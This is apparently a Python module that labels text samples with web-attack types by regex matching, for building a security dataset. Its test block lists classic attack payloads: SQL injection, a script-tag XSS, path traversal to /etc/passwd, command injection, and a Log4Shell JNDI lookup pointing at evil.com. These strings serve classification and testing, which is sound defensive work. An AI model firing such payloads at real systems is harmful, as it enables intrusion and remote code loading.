# modules/label_normalizer.py - Dinamik label normalizasyonu

import json
import re
import os

class LabelNormalizer:
    def __init__(self, mapping_path="data/attack_mapping.json"):
        with open(mapping_path, "r", encoding="utf-8") as f:
            self.config = json.load(f)
        
        # Pattern'leri derle
        self.patterns = []
        for item in self.config["patterns"]:
            self.patterns.append({
                "compiled": re.compile(item["pattern"], re.IGNORECASE),
                "attack": item["attack"],
                "reasoning": item["reasoning"]
            })
    
    def normalize(self, text):
        """Metinden attack type ve reasoning çıkar"""
        for pattern in self.patterns:
            if pattern["compiled"].search(text):
                return pattern["attack"], pattern["reasoning"]
        return "Unknown", "unknown"
    
    def add_ground_truth(self, entry):
        """Entry'ye ground truth ekle"""
        text = entry.get("input", "") + " " + entry.get("context", "")
        attack_type, reasoning = self.normalize(text)
        
        entry["attack_type"] = attack_type
        entry["expected_reasoning"] = reasoning
        
        return entry

if __name__ == "__main__":
    normalizer = LabelNormalizer()
    
    test_texts = [
        "admin' OR '1'='1",
        "<script>alert(1)</script>",
        "../../../../etc/passwd",
        "127.0.0.1; id",
        "${jndi:ldap://evil.com}"
    ]
    
    for text in test_texts:
        attack, reasoning = normalizer.normalize(text)
        print(f"{text[:30]}... -> {attack} ({reasoning})")
